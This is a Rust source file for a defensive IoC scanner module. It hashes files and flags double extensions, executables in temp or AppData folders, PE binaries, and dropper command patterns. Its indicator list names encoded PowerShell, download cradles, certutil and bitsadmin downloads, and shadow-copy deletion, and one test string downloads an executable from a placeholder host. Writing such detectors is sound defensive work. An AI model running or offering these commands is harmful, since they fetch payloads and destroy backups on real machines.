//! Local indicator-of-compromise scanning. Reads files you point it at, hashes
//! them and looks for behaviours that malware launchers commonly contain. It
//! never executes, quarantines or deletes anything.

use std::path::{Path, PathBuf};

use async_trait::async_trait;
use serde_json::json;
use sha2::{Digest, Sha256};

use crate::core::{Error, Params, Result};
use crate::engine::ModuleContext;
use crate::modules::{Category, Finding, Module, ModuleMeta, ModuleOutput, ParamKind, ParamSpec};
use crate::utils::{fmt_bytes, truncate};

static IOC_PARAMS: [ParamSpec; 3] = [
    ParamSpec {
        key: "path",
        label: "Directory or file",
        kind: ParamKind::Text,
        default: "",
        help: "Scanned read-only. Nothing is executed, moved or deleted.",
    },
    ParamSpec {
        key: "max_files",
        label: "File budget",
        kind: ParamKind::Number,
        default: "200",
        help: "Upper bound on files inspected (1-500).",
    },
    ParamSpec {
        key: "max_size_kb",
        label: "Max file size (KB)",
        kind: ParamKind::Number,
        default: "8192",
        help: "Larger files are skipped (64-32768).",
    },
];

static IOC_META: ModuleMeta = ModuleMeta {
    id: "analysis.ioc",
    name: "IoC scanner",
    category: Category::Analysis,
    summary: "Flags launcher-like files and malware command patterns in a directory, with SHA-256 hashes.",
    params: &IOC_PARAMS,
};

pub struct IocScan;

/// Command fragments that appear in droppers and launchers. These are matched
/// case-insensitively against text files; each is a behaviour, not a verdict.
const TEXT_INDICATORS: [(&str, &str); 12] = [
    ("encoded PowerShell", "-encodedcommand"),
    ("encoded PowerShell (short)", "powershell -enc"),
    ("base64 decode in script", "frombase64string"),
    ("download cradle", "invoke-webrequest"),
    ("download cradle (alias)", "invoke-expression"),
    ("IEX download", "iex(new-object"),
    ("bitsadmin transfer", "bitsadmin /transfer"),
    ("certutil download", "certutil -urlcache"),
    ("shadow copy deletion", "vssadmin delete shadows"),
    ("scheduled task creation", "schtasks /create"),
    ("Run key write", "reg add"),
    ("mshta remote script", "mshta http"),
];

// Paths are normalised to backslashes, so the POSIX `/tmp` form becomes `\tmp`.
const LAUNCH_DIRS: [&str; 6] = [
    "\\temp\\",
    "\\appdata\\",
    "\\downloads\\",
    "\\public\\",
    "\\startup\\",
    "\\tmp\\",
];

const DANGEROUS_EXT: [&str; 11] = [
    "exe", "scr", "bat", "cmd", "com", "pif", "js", "vbs", "ps1", "hta", "lnk",
];

const DECOY_EXT: [&str; 11] = [
    "pdf", "doc", "docx", "xls", "xlsx", "jpg", "jpeg", "png", "txt", "mp4", "zip",
];

fn extension_of(name: &str) -> String {
    Path::new(name)
        .extension()
        .map(|ext| ext.to_string_lossy().to_ascii_lowercase())
        .unwrap_or_default()
}

/// `invoice.pdf.exe` — a document extension in front of an executable one.
fn double_extension(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    let parts: Vec<&str> = lower.rsplit('.').take(3).collect();
    if parts.len() < 3 {
        return false;
    }
    let last = parts[0];
    let middle = parts[1];
    DANGEROUS_EXT.contains(&last) && DECOY_EXT.contains(&middle)
}

fn in_launch_directory(path: &Path) -> bool {
    let lower = path
        .to_string_lossy()
        .replace('/', "\\")
        .to_ascii_lowercase();
    LAUNCH_DIRS.iter().any(|needle| lower.contains(needle))
}

fn pe_header(bytes: &[u8]) -> bool {
    bytes.len() > 64 && &bytes[..2] == b"MZ"
}

/// Every text indicator present in a sample, case-insensitively.
fn text_hits(text: &str) -> Vec<&'static str> {
    let lower = text.to_ascii_lowercase();
    TEXT_INDICATORS
        .iter()
        .filter(|(_, needle)| lower.contains(needle))
        .map(|(label, _)| *label)
        .collect()
}

fn collect(root: &Path, depth: usize, budget: usize, out: &mut Vec<PathBuf>) {
    if out.len() >= budget || depth > 5 {
        return;
    }
    if root.is_file() {
        out.push(root.to_path_buf());
        return;
    }
    let Ok(entries) = std::fs::read_dir(root) else {
        return;
    };
    for entry in entries.flatten() {
        if out.len() >= budget {
            break;
        }
        let path = entry.path();
        if path.is_dir() {
            collect(&path, depth + 1, budget, out);
        } else if path.is_file() {
            out.push(path);
        }
    }
}

fn sha256_hex(bytes: &[u8]) -> String {
    let mut hasher = Sha256::new();
    hasher.update(bytes);
    hex::encode(hasher.finalize())
}

#[async_trait]
impl Module for IocScan {
    fn meta(&self) -> &'static ModuleMeta {
        &IOC_META
    }

    async fn run(&self, ctx: &ModuleContext, params: &Params) -> Result<ModuleOutput> {
        ctx.check()?;
        let path = params.str("path")?.trim().to_string();
        if path.is_empty() {
            return Err(Error::bad("path", "a directory or file is required"));
        }
        let budget = params.u64_or("max_files", 200).clamp(1, 500) as usize;
        let max_size = params.u64_or("max_size_kb", 8192).clamp(64, 32_768) * 1024;
        let root = PathBuf::from(&path);
        if !root.exists() {
            return Err(Error::bad("path", format!("`{path}` does not exist")));
        }

        let mut files: Vec<PathBuf> = Vec::new();
        collect(&root, 0, budget, &mut files);
        files.sort();

        let mut out = ModuleOutput::new();
        out.push(Finding::info("root", root.display().to_string()));
        out.push(Finding::info(
            "candidates",
            format!("{} file(s) in budget", files.len()),
        ));

        let mut inspected = 0usize;
        let mut skipped = 0usize;
        let mut matches: Vec<serde_json::Value> = Vec::new();
        let mut flagged = 0usize;

        for file in files.iter() {
            if ctx.check().is_err() {
                break;
            }
            let Ok(metadata) = file.metadata() else {
                continue;
            };
            if metadata.len() > max_size {
                skipped += 1;
                continue;
            }
            let Ok(bytes) = std::fs::read(file) else {
                continue;
            };
            inspected += 1;

            let name = file
                .file_name()
                .map(|name| name.to_string_lossy().into_owned())
                .unwrap_or_default();
            let mut reasons: Vec<String> = Vec::new();

            if double_extension(&name) {
                reasons.push(format!(
                    "double extension (.{} on an executable)",
                    extension_of(&name)
                ));
            }
            let executable = DANGEROUS_EXT.contains(&extension_of(&name).as_str());
            if executable && in_launch_directory(file) {
                reasons.push("executable inside a user-writable launch directory".to_string());
            }
            if pe_header(&bytes) && in_launch_directory(file) {
                reasons.push("PE binary outside Program Files".to_string());
            }
            if !bytes.contains(&0) {
                let text = String::from_utf8_lossy(&bytes[..bytes.len().min(512 * 1024)]);
                for hit in text_hits(&text) {
                    reasons.push(format!("command pattern: {hit}"));
                }
            }

            if reasons.is_empty() {
                continue;
            }
            flagged += 1;
            let digest = sha256_hex(&bytes);
            let primary = reasons.first().cloned().unwrap_or_default();
            let severe = reasons.iter().any(|reason| reason.starts_with("PE binary"));
            let label = format!("{} · {}", truncate(&name, 30), truncate(&digest, 16));
            let detail = format!(
                "{} — {} ({}), {} reason(s)",
                truncate(&file.display().to_string(), 90),
                primary,
                fmt_bytes(metadata.len()),
                reasons.len()
            );
            if severe {
                out.push(Finding::high(label, detail));
            } else {
                out.push(Finding::warn(label, detail));
            }
            matches.push(json!({
                "path": file.display().to_string(),
                "sha256": digest,
                "size": metadata.len(),
                "reasons": reasons,
            }));
        }

        out.push(Finding::info(
            "inspected",
            format!("{inspected} file(s), {skipped} skipped for size"),
        ));
        if flagged == 0 {
            out.push(Finding::ok(
                "result",
                "no launcher or command indicators matched",
            ));
        } else {
            out.push(Finding::warn(
                "result",
                format!("{flagged} file(s) matched one or more indicators"),
            ));
            out.note("hashes are for sharing with a defender or sandbox; the scanner does not decide whether a file is malicious");
        }

        Ok(out.with_data(json!({
            "root": root.display().to_string(),
            "inspected": inspected,
            "flagged": flagged,
            "matches": matches,
        })))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn recognises_double_extensions() {
        assert!(double_extension("invoice.pdf.exe"));
        assert!(double_extension("photo.JPG.SCR"));
        assert!(!double_extension("report.pdf"));
        assert!(!double_extension("tool.exe"));
        assert!(!double_extension("archive.tar.gz"));
    }

    #[test]
    fn detects_command_patterns() {
        let sample = "powershell -enc SQBFAFgA ; certutil -urlcache -f http://x/y y.exe";
        let hits = text_hits(sample);
        assert!(hits.contains(&"encoded PowerShell (short)"));
        assert!(hits.contains(&"certutil download"));
        assert!(text_hits("normal build output").is_empty());
    }

    #[test]
    fn flags_launch_directories() {
        assert!(in_launch_directory(Path::new(
            "C:\\Users\\a\\AppData\\Roaming\\x.exe"
        )));
        assert!(in_launch_directory(Path::new("/tmp/payload.sh")));
        assert!(!in_launch_directory(Path::new(
            "C:\\Program Files\\App\\app.exe"
        )));
    }

    #[test]
    fn recognises_pe_headers() {
        let mut bytes = vec![0u8; 128];
        bytes[0] = b'M';
        bytes[1] = b'Z';
        assert!(pe_header(&bytes));
        assert!(!pe_header(b"#!/bin/sh\n"));
    }
}
